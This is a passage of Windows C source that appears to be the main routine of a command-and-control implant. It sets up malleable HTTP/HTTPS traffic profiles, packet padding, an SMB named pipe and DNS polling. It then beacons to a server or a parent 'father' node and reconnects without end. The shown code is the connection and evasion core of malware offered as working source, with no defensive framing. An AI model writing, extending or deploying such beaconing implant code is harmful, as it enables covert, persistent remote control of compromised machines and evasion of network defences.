    HANDLE hConsole = GetStdHandle(STD_INPUT_HANDLE);
    if (hConsole != INVALID_HANDLE_VALUE) {
        DWORD mode = 0;
        if (GetConsoleMode(hConsole, &mode)) {
            mode &= ~ENABLE_QUICK_EDIT_MODE;
            mode |= ENABLE_EXTENDED_FLAGS;
            SetConsoleMode(hConsole, mode);
        }
    }

    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        printf("WSAStartup failed.\n");
        return 1;
    }
    if (sodium_init() < 0) {
        printf("libsodium init failed\n");
        return 1;
    }

    InitializeCriticalSection(&send_mutex);
    InitializeCriticalSection(&route_send_mutex);
    InitializeCriticalSection(&listener_list_mutex);
    InitializeCriticalSection(&routing_table_mutex);
    InitializeCriticalSection(&ctr_mutex);
    InitializeCriticalSection(&pending_list_mutex);
    listener_list = NULL;

    if (IS_DNS) {
        strncpy(g_dns_domain, DNS_DOMAIN, sizeof(g_dns_domain) - 1);
        g_dns_domain[sizeof(g_dns_domain) - 1] = '\0';
        g_dns_poll_ms = DNS_POLL_MS;
    }

    if (IS_HTTP) {
        http_apply_profile(HTTP_USER_AGENT_CFG, HTTP_CONTENT_TYPE_CFG,
                           HTTP_PATH_DATA_CFG, HTTP_PATH_HS_CFG,
                           HTTP_EXTRA_HEADERS_CFG);
    } else if (IS_HTTPS) {
        https_apply_profile(HTTP_USER_AGENT_CFG, HTTP_CONTENT_TYPE_CFG,
                            HTTP_PATH_DATA_CFG, HTTP_PATH_HS_CFG,
                            HTTP_EXTRA_HEADERS_CFG);
    }

    http_set_padding(PKT_PAD_MIN, PKT_PAD_MAX);
    https_set_padding(PKT_PAD_MIN, PKT_PAD_MAX);
    tcp_set_padding(PKT_PAD_MIN, PKT_PAD_MAX);
    smb_set_padding(PKT_PAD_MIN, PKT_PAD_MAX);
    smb_apply_pipe_name(SMB_PIPE_NAME);

    upstream_trans = transport_get(UPSTREAM_TRANSPORT);
    if (!upstream_trans) {
        printf("Transport %s not found\n", UPSTREAM_TRANSPORT);
        return 1;
    }

    const char *up_host = (LEVEL_CLIENT == 1) ? SERVER_IP  : FATHER_IP;
    int         up_port = (LEVEL_CLIENT == 1) ? SERVER_PORT : FATHER_PORT;

    printf("[DEBUG] transport found: %s\n", upstream_trans->name);
    printf("[DEBUG] connection to %s:%d\n", up_host, up_port);

    upstream_conn = upstream_trans->connect(up_host, up_port);

    printf("[DEBUG] connect returned: %p\n", (void*)upstream_conn);
    if (!upstream_conn) {
        printf("Connection failed\n");
        WSACleanup();
        return 1;
    }
    printf("Connected.\n");

    if (IS_HTTP) {
        printf("[HTTP] starting HTTP mode\n");
        http_beacon_loop(upstream_conn, upstream_trans);
    } else if (IS_HTTPS) {
        printf("[HTTPS] starting HTTPS mode\n");
        http_beacon_loop(upstream_conn, upstream_trans);
    } else if (IS_DNS) {
        printf("[DNS] starting DNS mode\n");
        handle_connection(upstream_conn, upstream_trans);

        /* reconnection loop for DNS */
        while (1) {
            printf("[DNS] connection lost, reconnecting in %ums...\n",
                   (unsigned)g_reconnect_delay_ms);
            Sleep(g_reconnect_delay_ms);

            const char *host = (LEVEL_CLIENT == 1) ? SERVER_IP  : FATHER_IP;
            int         port = (LEVEL_CLIENT == 1) ? SERVER_PORT : FATHER_PORT;

            upstream_conn = upstream_trans->connect(host, port);
            if (!upstream_conn) { printf("[DNS] reconnect failed\n"); continue; }

            handle_connection(upstream_conn, upstream_trans);
        }
    } else {
        /* TCP / SMB */
        handle_connection(upstream_conn, upstream_trans);

        /* reconnection loop */
        while (1) {
            printf("[%s] connection lost, reconnecting in %ums...\n",
                   upstream_trans->name ? upstream_trans->name : "TCP",
                   (unsigned)g_reconnect_delay_ms);
            Sleep(g_reconnect_delay_ms);

            const char *host = (LEVEL_CLIENT == 1) ? SERVER_IP  : FATHER_IP;
            int         port = (LEVEL_CLIENT == 1) ? SERVER_PORT : FATHER_PORT;

            upstream_conn = upstream_trans->connect(host, port);
            if (!upstream_conn) {
                printf("[RECONNECT] reconnect failed\n");
                continue;
            }

            handle_connection(upstream_conn, upstream_trans);
        }
    }

    DeleteCriticalSection(&send_mutex);
    DeleteCriticalSection(&listener_list_mutex);
    DeleteCriticalSection(&routing_table_mutex);
    DeleteCriticalSection(&ctr_mutex);
    WSACleanup();
    return 0;
}